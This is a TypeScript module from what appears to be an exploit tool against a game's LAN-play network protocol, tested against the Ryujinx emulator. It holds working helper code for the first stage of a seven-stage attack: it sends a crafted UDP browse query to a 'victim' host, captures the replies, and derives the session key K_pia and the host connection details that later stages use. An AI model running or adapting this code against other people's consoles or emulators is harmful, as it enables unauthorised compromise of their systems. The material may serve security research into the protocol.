/**
 * Shared exploit orchestration helpers used by both the v4.0.1 and v3.0.4
 * profiles: UDP bind error context and the UDP :30000 active type-0 browse
 * query -> 0x551 reply tail -> K_pia derivation.
 */

import { buildType0Query, deriveKPiaFromBrowseReply, type BrowseHostConnectionInfo } from "./wire.ts";
import { uint32ToIpv4 } from "./ipv4.ts";
import { delay, type Logger } from "./logger.ts";
import type { ResolvedExploitOptions } from "../options.ts";
import { UdpSocket } from "./udp.ts";

export interface DeriveKPiaOptions {
  stageLabel?: string;
  attempts?: number;
  retryGapMs?: number;
}

export interface DerivedKPia {
  kPia: Buffer;
  tail: Buffer;
  replyCount: number;
  hostConnectionId?: BrowseHostConnectionInfo;
}

export function errorMessage(err: unknown): string {
  return err instanceof Error ? err.message : String(err);
}

export async function bindWithContext(socket: UdpSocket, address: string, port: number, label: string): Promise<void> {
  try {
    await socket.bind(address, port);
  } catch (err) {
    throw new Error(
      `Failed to bind ${label} UDP socket on ${address}:${port}: ${errorMessage(err)}. ` +
        `If this is loopback/Ryujinx, check that the port is free or pass --port-a/--port-b.`
    );
  }
}

export async function deriveKPia(
  options: ResolvedExploitOptions,
  logger: Logger,
  config: DeriveKPiaOptions = {}
): Promise<DerivedKPia> {
  const stageLabel = config.stageLabel ?? "[1/7]";
  const attempts = config.attempts ?? 1;
  const retryGapMs = config.retryGapMs ?? 250;

  for (let attempt = 1; attempt <= attempts; attempt += 1) {
    if (attempt > 1) {
      logger.info(`${stageLabel} Retrying type-0 browse query (attempt ${attempt}/${attempts})...`);
    }
    const query = buildType0Query(options.broadcastIp);
    logger.debug(
      `${stageLabel} type-0 query len=0x${query.packet.length.toString(16)} ` +
        `K_req=${query.keyReq.toString("hex")} iv=${query.iv.toString("hex")}`
    );
    const socket = new UdpSocket();
    try {
      await bindWithContext(socket, options.sourceIp, 0, "type-0 query");
      await socket.send(query.packet, options.browsePort, options.targetHost);
      let tail: Buffer | null = null;
      let kPiaDerived: Buffer | null = null;
      let replyCount = 0;
      let hostConnectionId: BrowseHostConnectionInfo | null = null;
      const deadline = Date.now() + options.timeoutMs;
      while (Date.now() < deadline && replyCount < 3) {
        const remaining = deadline - Date.now();
        if (remaining <= 0) break;
        const received = await socket.recv(remaining);
        if (!received) break;
        logger.debug(
          `${stageLabel} browse reply from ${received.rinfo.address}:${received.rinfo.port} ` +
            `len=0x${received.data.length.toString(16)}`
        );
        if (received.data.length === 0x551) {
          replyCount += 1;
          const derived = deriveKPiaFromBrowseReply(received.data);
          tail = derived.tail;
          kPiaDerived = derived.kPia;
          hostConnectionId = derived.hostConnectionId;
          if (hostConnectionId) {
            options.browseHostConnectionId = hostConnectionId;
            logger.debug(
              `${stageLabel} 0x551 reply #${replyCount} hostConnectionId=${uint32ToIpv4(hostConnectionId.ipv4U32)}:` +
                `0x${hostConnectionId.port.toString(16)} field=0x${hostConnectionId.field.toString(16)} ` +
                `id=0x${hostConnectionId.connectionId.toString(16)}`
            );
          }
          if (hostConnectionId && uint32ToIpv4(hostConnectionId.ipv4U32) !== options.victimLanIp) {
            logger.info(
              `[info] Browse reply host IPv4 ${uint32ToIpv4(hostConnectionId.ipv4U32)} differs from ` +
                `--victim-lan-ip ${options.victimLanIp}; using the advertised host connection ID/port for type-3`
            );
          }
          logger.debug(
            `${stageLabel} 0x551 reply #${replyCount} tail=${tail.toString("hex")} ` +
              `K_pia=${derived.kPia.toString("hex")}`
          );
        }
      }
      if (tail && kPiaDerived) {
        return {
          kPia: kPiaDerived,
          tail,
          replyCount,
          ...(hostConnectionId ? { hostConnectionId } : {})
        };
      }
      logger.debug(
        `${stageLabel} no 0x551-byte UDP :${options.browsePort} active type-0 reply within ${options.timeoutMs} ms` +
          (attempt < attempts ? `; retrying after ${retryGapMs} ms` : "")
      );
    } finally {
      await socket.close();
    }
    if (attempt < attempts) {
      await delay(retryGapMs);
    }
  }

  throw new Error(
    `No 0x551-byte UDP :${options.browsePort} active type-0 reply received within ${options.timeoutMs} ms` +
      (attempts > 1 ? ` after ${attempts} attempts` : "") +
      ". Is the Ryujinx LAN Play host room active and at character select?"
  );
}

/** Candidate outbound type-2 reply IV IPs, in decrypt priority order. */
export function candidateReplyIps(options: ResolvedExploitOptions): string[] {
  return [options.victimLanIp, options.sourceIp, "127.0.0.1"];
}
